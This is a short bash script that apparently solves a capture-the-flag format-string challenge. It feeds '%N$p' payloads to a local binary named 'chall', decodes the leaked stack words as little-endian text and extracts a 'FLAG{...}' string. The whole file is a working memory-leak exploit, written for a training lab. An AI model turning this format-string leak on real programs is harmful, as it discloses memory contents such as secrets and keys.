#!/usr/bin/env bash
# 04 Format string from a Kali terminal: leak %N$p one position per run, decode each word as little-endian text.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
cd ../public/04
out=""
for i in $(seq 6 20); do
  w=$(echo "%$i\$p" | ./chall | grep -o '0x[0-9a-f]*' | head -1 || true)
  [ -z "$w" ] && continue
  txt=$(printf '%016x' "$w" | fold -w2 | tac | tr -d '\n' | xxd -r -p | tr -d '\0\n')   # reverse the 8 bytes (little-endian)
  if [[ -n "$txt" && "$txt" =~ ^[[:print:]]+$ && "$txt" != *%* ]]; then echo "    %$i\$p = $w -> $txt"; out+="$txt"; fi
done
echo "[*] joined: $out"
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' <<<"$out" | head -1)"
